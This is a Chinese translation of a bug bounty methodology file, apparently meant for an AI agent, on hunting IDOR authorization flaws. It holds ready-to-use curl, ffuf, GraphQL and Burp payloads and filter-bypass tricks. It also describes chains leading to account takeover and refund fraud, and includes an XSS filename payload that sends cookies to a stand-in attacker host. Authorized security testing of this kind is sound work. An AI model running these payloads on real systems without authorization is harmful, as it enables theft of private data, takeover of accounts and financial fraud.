---
name: hunt-idor
description: Hunting skill for idor vulnerabilities. Built from 39 cited public bug bounty reports. Use when hunting idor on any target.
sources: github, hackerone_public
report_count: 39
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-idor/SKILL.md](../../../../skills/hunt-idor/SKILL.md)

## 高价值目标

**为什么 IDOR 回报丰厚：**

- 无需绕过认证即可直接访问其他用户的数据，影响清晰、可证明
- 易于与权限提升、金融欺诈和账户接管组成利用链
- 几乎影响所有拥有用户自有资源的应用

**最高价值资产类型（按潜在赏金排序）：**

| 资产类型            | 回报丰厚的原因                                             |
| ------------------- | ---------------------------------------------------------- |
| 财务文档 / 计费 API | 个人身份信息（PII）+ 财务数据暴露（Shopify、Uber、PayPal） |
| 私有仓库 / 源代码   | 知识产权窃取、关键数据丢失（GitHub）                       |
| 用户消息 / 私信     | 大规模隐私侵犯（Reddit）                                   |
| 账户管理端点        | 添加/删除用户、权限提升（PayPal、Mozilla）                 |
| 业务/组织管理       | 跨租户提权、员工 PII（Uber）                               |
| 内容审核/管理操作   | 运营破坏（Reddit 版主日志）                                |

**对 IDOR 赏金最高的项目：**

- 多租户平台（SaaS、B2B 工具）
- 金融科技公司和支付处理商
- 拥有私密内容的社交平台
- 具备组织/仓库隔离的开发者工具

---

## 攻击面信号

**明显指向 IDOR 的 URL 模式：**

```
/api/v1/users/{id}/
/api/v*/orders/{order_id}
/invoices/download?id=
/reports/{uuid}/
/messages/{thread_id}
/admin/orgs/{org_id}/members
/migration/{migration_id}/files
/graphql (query params with IDs)
/api/business/{business_id}/
/vouchers/{voucher_id}/policy
```

**响应头信号：**

- 接受原始 ID 的端点上出现 `Content-Type: application/json`
- 缺少 `X-Frame-Options` 或存在 CORS 配置错误，同时伴随 ID 参数
- `Authorization: Bearer` 令牌作用域为用户级，却能访问组织级资源

**JavaScript 源代码模式：**

```javascript
// Look for hardcoded or interpolated IDs in JS
fetch(`/api/v1/users/${userId}/profile`)
axios.get('/invoices/' + invoiceId)
graphql query { billingDocument(id: $docId) }
// Redux/state stores exposing foreign IDs
state.currentUser.organizationId
```

**技术栈信号：**

- GraphQL 端点（基于查询的 IDOR 经常被遗漏）
- 使用连续整数 ID 的 REST API（最易受攻击）
- 可预测或在其他响应中泄露的 UUID
- 带有 `org_id`、`account_id`、`business_id` 参数的多租户 SaaS 应用
- 移动应用（用 Burp 抓 APK，移动 API 经常跳过授权检查）

---

## 分步漏洞挖掘方法论

1. **梳理应用中的所有对象引用**
   - 以用户 A 身份认证并浏览每个功能
   - 在 Burp Suite 中捕获所有请求
   - 筛选包含以下内容的请求：`id=`、`_id=`、`uuid=`、`/v1/{noun}/{id}`、带数字/UUID 值的查询参数

2. **枚举 ID 类型**
   - 连续整数 → 枚举 ±1、±100
   - UUID → 检查是否出现在其他响应或 JS 文件中
   - 哈希 ID → 检查是否泄露于公开端点、元数据或 GraphQL introspection

3. **创建两个独立账户（相同权限级别）**
   - 用户 A：资源所有者
   - 用户 B：攻击者账户
   - 在以用户 A 身份认证时记录属于用户 A 的所有 ID

4. **以用户 B 的身份重放用户 A 的资源 ID**
   - 将会话 cookie/令牌替换为用户 B 的凭据
   - 发送引用用户 A 对象 ID 的相同请求
   - 对每个端点测试所有 HTTP 方法：GET、POST、PUT、PATCH、DELETE

5. **测试跨租户/跨组织场景**
   - 在独立的组织/业务中创建账户
   - 测试组织 B 的会话能否引用组织 A 的 ID
   - 特别关注管理/管理员端点

6. **专门测试 GraphQL**
   - 运行 introspection：`{ __schema { queryType { fields { name } } } }`
   - 对每个接受 `id` 参数的查询/mutation，替换为其他用户的 ID
   - 同时测试查询（读）和 mutation（写/删除）

7. **测试写/破坏性操作，而不仅是读取**
   - 用户 B 能否 DELETE 用户 A 的资源？
   - 用户 B 能否 MODIFY 用户 A 的内容？
   - 用户 B 能否 ADD 自身到用户 A 的账户？

8. **将 IDOR 串联成链**
   - 用第一个 IDOR 泄露的数据（组织 ID、用户 ID）支撑下一个
   - IDOR → 泄露的 ID → 第二个 IDOR → 权限提升

9. **测试改变状态的边界情况**
   - 已过期但仍可被接受的令牌/邀请
   - 资源 ID 上的竞态条件
   - 间接引用：`?sort=id` 或 `?filter[user_id]=`

10. **记录确切的差异**
    - 确认用户 B 对用户 A 的资源没有合法访问权限
    - 截图/记录 200 OK 与预期 403/404 的对比

---

## payload 与检测模式

**使用 curl 的基础 IDOR 测试（替换 cookie/令牌）：**

```bash
# Get User A's resource ID while authenticated as A
curl -s -H "Cookie: session=USER_A_SESSION" \
  https://target.com/api/v1/invoices/12345

# Replay with User B's session
curl -s -H "Cookie: session=USER_B_SESSION" \
  https://target.com/api/v1/invoices/12345

# Success = 200 OK with User A's data
```

**GraphQL IDOR 测试：**

```bash
curl -s -X POST https://target.com/graphql \
  -H "Authorization: Bearer USER_B_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ billingDocument(id: \"USER_A_DOC_ID\") { id amount pdfUrl } }"}'
```

**使用 ffuf 枚举连续 ID：**

```bash
ffuf -u "https://target.com/api/v1/orders/FUZZ" \
  -w ids.txt \
  -H "Authorization: Bearer USER_B_TOKEN" \
  -mc 200 \
  -o idor_results.json
```

**生成连续 ID 词表：**

```python
# Generate IDs around a known value
known_id = 48291
with open("ids.txt", "w") as f:
    for i in range(known_id - 500, known_id + 500):
        f.write(str(i) + "\n")
```

**用于 IDOR 扫描的 Burp Intruder payload：**

```
GET /api/messages/§12345§ HTTP/1.1
Host: target.com
Authorization: Bearer USER_B_TOKEN

# Mark §12345§ as injection point
# Use numeric sequential payload: 12000-13000
# Filter responses by length difference or status 200
```

**抓取 JavaScript 以获取泄露的 ID：**

```bash
# Find IDs in JS bundles
curl -s https://target.com/static/app.js | grep -Eo '"id":"[a-f0-9-]{36}"' | sort -u

# Find object references in API responses
curl -s -H "Cookie: session=USER_A" \
  https://target.com/api/v1/dashboard | python3 -m json.tool | grep -i "_id"
```

**用于源代码审计的 Grep 模式：**

```bash
# Missing authorization checks in common frameworks
grep -r "findById\|findOne\|getById" --include="*.js" .
grep -r "params\[:id\]\|params\['id'\]" --include="*.rb" .
grep -r "request\.args\.get\('id'\)" --include="*.py" .

# Look for direct ORM queries without user scoping
grep -r "Model\.find(params" --include="*.js" .
# vs secure pattern: Model.find({ id: params.id, userId: req.user.id })
```

**通过 HTTP 方法篡改实现 IDOR：**

```bash
# Try undocumented methods
for method in GET POST PUT PATCH DELETE OPTIONS HEAD; do
  echo "=== $method ==="
  curl -s -X $method \
    -H "Authorization: Bearer USER_B_TOKEN" \
    https://target.com/api/v1/users/USER_A_ID/profile
done
```

---

## 常见根本原因

1. **ORM 查询中缺少所有权检查**

   ```javascript
   // VULNERABLE: fetches any record
   const invoice = await Invoice.findById(req.params.id);
   
   // SECURE: scopes to authenticated user
   const invoice = await Invoice.findOne({ _id: req.params.id, userId: req.user.id });
   ```

2. **仅在路由层授权，而非对象层**
   - 开发者检查“用户是否已登录？”，却不检查“该用户是否拥有此对象？”
   - 中间件确认了认证；各个处理程序却跳过所有权验证

3. **信任请求体中客户端提供的 ID**
   - 移动应用或 SPA 在 POST body 中发送 `org_id`；服务器直接使用它，而不验证调用者是否属于该组织

4. **缺少字段级授权的 GraphQL resolver**
   - 查询 resolver 从数据库按 ID 获取数据，却不检查请求用户是否有权限
   - 当 resolver 由 schema 自动生成时尤其常见

5. **不同 HTTP 方法之间授权不一致**
   - GET 端点受保护；同一资源路径上的 POST/DELETE 却不受保护
   - 在由不同开发人员逐步构建的 API 中很常见

6. **通过关联对象暴露的间接引用**
   - 对象 A（可访问）包含指向对象 B（本应私有）的引用
   - 开发者只保护对 B 的直接访问，而不保护通过 A 的间接引用

7. **竞态条件和基于状态的 IDOR**
   - 授权在创建时检查，而非访问时检查
   - 授予权限被撤销后，邀请/令牌仍然有效

8. **多租户隔离失败**
   - 开发者实现了按用户访问控制，却忘了跨组织边界
   - 存在 `user_id` 检查；缺少 `org_id` / `tenant_id` 检查

---

## 绕过技术

**防御：用 UUID 替代连续整数**

- 绕过：UUID 经常泄露于其他 API 响应、通知邮件、webhook、GraphQL 查询或 JS 源代码
- 技巧：从可访问端点收集 UUID，然后重放到受限端点

**防御：间接/哈希对象引用**

- 绕过：解码哈希（通常是 base64 或简单混淆），或在其他响应中找到原始 ID
- 技巧：`echo "dXNlcl8xMjM0NQ==" | base64 -d` → `user_12345`

**防御：每个资源的短期令牌**

- 绕过：如果服务器只校验令牌格式而不校验绑定关系，令牌有时可跨用户重用
- 技巧：使用你自己的令牌访问其他用户的资源 ID

**防御：对枚举进行速率限制**

- 绕过：缓慢枚举（1 req/5s）、使用分布式 IP，或利用无需枚举的 IDOR（你已从其他泄露中获知目标 ID）

**防御：在 WHERE 子句中检查 `user_id`**

- 绕过：检查同一端点是否存在于不同 API 版本（`/v1/` 与 `/v2/`），授权逻辑通常特定于版本
- 技巧：检查 JS 包中是否包含旧版 API 版本的调用

**防御：CORS 限制**

- 绕过：IDOR 不需要跨源利用，你正使用自己的会话直接测试 API 端点

**防御：通过服务端会话实现“不透明”引用**

- 绕过：寻找任何会*返回*内部 ID 的端点，然后在其他地方使用它；API 经常在 `Location` 头、错误消息或元数据中暴露 ID

**防御：对常见模式的参数过滤/WAF**

- 绕过：尝试嵌套 JSON `{"data": {"id": "VICTIM_ID"}}`、HTTP 参数污染 `?id=own_id&id=victim_id`，或参数名变体 `user_id`、`userId`、`uid`、`account`

---

## Gate 0 验证

在撰写报告之前，回答全部三个问题：

1. **攻击者现在能做什么？**
   要具体：“拥有有效账户的攻击者可以向 `/api/v1/invoices/{victim_invoice_id}` 发送 GET 请求，并收到受害者的完整计费文档，包括姓名、地址和付款金额，且与该账户没有任何关联关系。”

2. **受害者损失了什么？**
   映射到 CIA 三要素：机密性（数据被暴露）、完整性（数据被篡改）或可用性（数据被删除）。“受害者失去私人财务记录的机密性”或“受害者的内容被第三方删除”，含糊的回答不合格。

3. **能否从零开始在 10 分钟内复现？**
   - 创建两个全新账户 ✓
   - 记录包含受害者 ID 的精确 HTTP 请求 ✓
   - 显示受害者数据的 200 OK 响应（或已确认的状态变更）✓
   - 不依赖预先存在的状态或时序 ✓

   如果你无法可复现地演示，就不要提交报告。

---

## 真实影响示例

**场景 1：财务数据暴露 + 跨账户计费欺诈（Uber 风格）**
攻击者发现两个相关的 IDOR：一个允许读取任意组织的代金券策略配置（暴露组织 ID、员工邮箱列表和支付方式），另一个允许使用这些泄露的 ID 修改代金券策略。将二者串联后，攻击者可以将费用重定向到任意企业账户、暴露跨组织的员工 PII，并接管邀请链接，而这一切都无需超出普通用户账户的任何提升权限。影响：整个 B2B 平台上的金融欺诈 + 大规模 PII 暴露。

**场景 2：通过迁移端点上的 IDOR 读取私有仓库（GitHub 风格）**
迁移功能允许用户向迁移作业上传文件。`migration_id` 参数未根据已认证用户的所有权进行校验。攻击者创建自己的迁移，观察 ID 格式，然后替换为其他用户的私有迁移 ID，从而获得对原本无权访问的私有仓库源代码文件的读取权限。影响：对私有知识产权的完全机密性绕过。

**场景 3：通过消息 IDOR 的账户接管链（Reddit 风格）**
攻击者在消息 API 端点中替换 `thread_id`，从而访问其他用户的私密消息线程。响应包含消息内容、元数据，以及至关重要的、通过内部消息发送的会话或验证令牌。攻击者利用消息中发现的令牌执行账户恢复步骤，将只读 IDOR 升级为完全的账户接管。影响：大规模完全攻陷目标用户的账户。

---

## 利用链与组合（高级挖掘）

单独的 IDOR 在跨租户*读取*场景下只能拿到 Low-Medium。真正的高额赏金在于将 IDOR 链接到通常不允许跨租户操作的*状态变更*原语，把“我能看到受害者的数据”变成“我接管了受害者的账户”。下面六条链是现代漏洞赏金项目上赏金最高的 IDOR 组合。

### 链 1：`/api/users/{id}/email` 上的 IDOR + 缺少重新认证 → 密码重置 → ATO

- **A.** 确认改邮箱端点上的 IDOR：从攻击者会话发送 `PUT /api/users/{victim_id}/email {"email":"attacker@evil"}`；服务器在没有所有权检查的情况下更改受害者的邮箱。
- **B.** 触发受害者账户的密码重置流程：服务器将重置链接发送到**新**邮箱（攻击者的邮箱）。
- **C.** 打开重置链接，设置新密码，以受害者身份登录。
- **影响：** 静默 ATO：受害者看不到改邮箱通知，因为更改通过 API 发生，而非通过带有自身审计日志、面向用户的“更改邮箱”UI。
- **真实形态：** 2018-2024 年间众多 SaaS 漏洞赏金披露中的经典 ATO 模式。交叉引用 `hunt-ato` 路径 2（无需重新认证的邮箱更改）。

### 链 2：文件下载上的 IDOR + 文件名控制的 `Content-Disposition` → 通过下载的反射型 XSS → 会话窃取

- **A.** `/api/files/{id}/download` 上的 IDOR 只要提供 ID 就返回任意用户的文件。
- **B.** 下载端点设置 `Content-Disposition: attachment; filename="<user-supplied-filename>"` 而未清理换行符或引号，攻击者上传文件名为 `"; <script>fetch('https://attacker/x?c='+document.cookie)</script>; foo.txt` 的文件。
- **C.** 受害者访问下载页面 → 浏览器在响应头上下文中将注入的脚本解释为 HTML → JS 以同源身份运行 → cookie/令牌外泄。
- **影响：** 通过 IDOR + 文件名控制的响应头实现 ATO：两个原语单独都不算严重，组合成链才是。
- **真实形态：** 多个已披露案例涉及 Office 365 SharePoint 下载端点、GitLab 附件下载、SaaS 导出端点。与 `hunt-xss` 链 1（响应头 XSS 类别）配对。

### 链 3：通过 GraphQL `node(id:)` GID + Relay 关系遍历的 IDOR → 跨租户大规模数据提取

- **A.** 目标使用带有 Relay 风格全局 ID 的 GraphQL（`gid://shopify/Customer/<n>` 或 base64 编码的 `type:id` 模式）。
- **B.** `node(id:"<victim_gid>") { ... on Customer { email orders { totalPrice paymentMethods { cardLast4 } } } }`：顶层 `node()` resolver 对请求者进行认证，但嵌套关系不会针对已解析的 Customer 重新检查所有权。
- **C.** 遍历 ID（解码 base64 以提取数字并递增），从整个客户群中窃取邮箱、订单总额和支付方式。
- **影响：** 跨租户大规模 PII/财务数据提取。一个漏洞，整个数据库。
- **真实形态：** Shopify Billing IDOR H1 #2207248（$5,000）；HackerOne PolicyPageAssetGroup IDOR H1 #1618347（$25,000）。交叉引用 `hunt-graphql` 已公开披露报告引用 #5 和 #2。

### 链 4：`/api/teams/{id}/members` 上的 IDOR + 请求体中的批量赋值 → 受害者团队上的角色提升

- **A.** 标准水平 IDOR：`POST /api/teams/{victim_team_id}/members {"email":"attacker@evil"}` 在无所有权检查的情况下将攻击者添加为普通成员。
- **B.** 请求体接受 API 未过滤的额外字段：`{"email":"attacker@evil", "role":"OWNER", "permissions":["*"]}`，批量赋值渗入 role 字段。
- **C.** 攻击者被以 OWNER 身份添加到受害者团队。现在拥有对受害者团队资源的完全管理员访问权限，并可移除真正的所有者。
- **影响：** 通过 IDOR + 批量赋值实现跨租户权限提升。SaaS 团队管理 API 上单一最高效的接管链。
- **真实形态：** Shopify 未公开的 `fileCopy` mutation H1 #981472（2020，$2,000）；Stripe `UpdateAtlasApplicationPerson` 跨租户 mutation H1 #1066203（2020）。交叉引用 `hunt-graphql` 已公开披露报告引用 #7 和 #8；与 `hunt-api-misconfig` 批量赋值章节配对。

### 链 5：软删除 IDOR + 移除后令牌仍有效 → 持久的跨租户访问

- **A.** 找出“移除成员”端点，它翻转 `active=false` 标志但不会使会话/PAT 失效。
- **B.** 以将被移除的用户身份登录；捕获会话 cookie 或 PAT。
- **C.** 让组织管理员通过正常流程移除该用户。等待。使用捕获的令牌重新发起 API 调用：此时 IDOR 是*时间性*的（按策略表该用户已不再拥有权限，但缓存的认证上下文仍然通过）。
- **影响：** 离职后数周的跨租户访问；GDPR/CCPA 违规暴露；潜在的勒索筹码。
- **真实形态：** Shopify 被移除员工持久化类别（2022）。交叉引用 `hunt-misc` 链 1：相同根本原因形态，不同起始原语。

### 链 6：双重 IDOR（`/users/{id}/orders → /orders/{order_id}/refund`）→ 对受害者商户的财务影响

- **A.** 第一个 IDOR：`GET /api/users/{victim_id}/orders` 在无所有权检查的情况下返回受害者的订单列表，产出合法的 `order_id` 值。
- **B.** 第二个 IDOR：`POST /api/orders/{order_id}/refund` 在不检查请求者是否拥有该商户/订单的情况下发起退款。
- **C.** 对受害者商户最近的每个订单触发退款。资金从商户转移到客户（该客户同样受攻击者控制）。
- **影响：** 受害者商户的直接财务损失。可在平台商户群体中大规模利用。
- **真实形态：** 2019-2023 年间多个已披露的电子商务平台 IDOR 链。交叉引用 `hunt-business-logic` 链（通过状态机混淆造成财务影响）。

### 操作者级模式

当你确认 A 处的读 IDOR 时，立即问：_什么状态变更接受同一个 ID，并且也可能存在 IDOR？_ 利用链通常是以下之一：(1) 终端步骤的密码重置/邮箱更改 → ATO；(2) 退款/提现/转账 → 财务影响；(3) 角色变更/成员添加 → 权限提升。如果你的读 IDOR 无法组合成其中任何一种，你能拿到的就是单独提交的赏金。要同时寻找两半：第二个往往更容易找到，因为它与第一个共享同一类认证缺陷。

交叉引用：

- `hunt-ato`：链 1、5
- `hunt-xss`：链 2
- `hunt-graphql`：链 3、4
- `hunt-misc`：链 5
- `hunt-business-logic`：链 6

---

## 相关技能与链

- **`hunt-auth-bypass`**：对象级授权失败加上路由级认证缺失是典型的 IDOR 放大器。链原语：ORM 查询中缺少 `req.user.id` 作用域 + 旧版 `/v1/` 路由缺少中间件 = 通过直接替换 ID 实现未认证的跨租户数据读取 → 完全无需任何会话即可批量导出 PII。
- **`hunt-ato`**：资料编辑 IDOR 是从“读取某人的数据”到“接管其账户”的最直接路径。链原语：`PATCH /api/users/{victim_uid}` 接受攻击者会话 + 受害者 UID → 设置 `email=attacker@evil.com` → 触发密码重置 → 重置链接到达攻击者 → 完全 ATO，且无需知晓受害者凭据。
- **`hunt-graphql`**：缺少字段级授权的 GraphQL resolver 默认就是 IDOR；introspection 直接把 schema 交给你。链原语：`__schema` introspection → 枚举每个接受 `id:` 参数的 mutation → 在 `updateUser`、`deleteOrg`、`transferBilling` mutation 中替换受害者 ID → 一次 introspection 查询即可批量扇出 IDOR。
- **`security-arsenal`**：当第一次直接替换返回 403 时，拉取 IDOR Bypass Tables 章节，获取 HTTP 参数污染 payload（`?id=own&id=victim`）、嵌套 JSON 包装（`{"data":{"id":"VICTIM"}}`）以及参数名变体（`uid`/`userId`/`user_id`/`account`）。
- **`triage-validation`**：在声称返回 200 但实际未泄露数据（空数组、被脱敏字段、响应体中带 200 状态的“access denied”）的 IDOR 为 Critical 之前，运行 Pre-Severity Gate。返回 200 但无数据的 IDOR 是 H1/Bugcrowd 上排名 #1 的 N/A 来源。
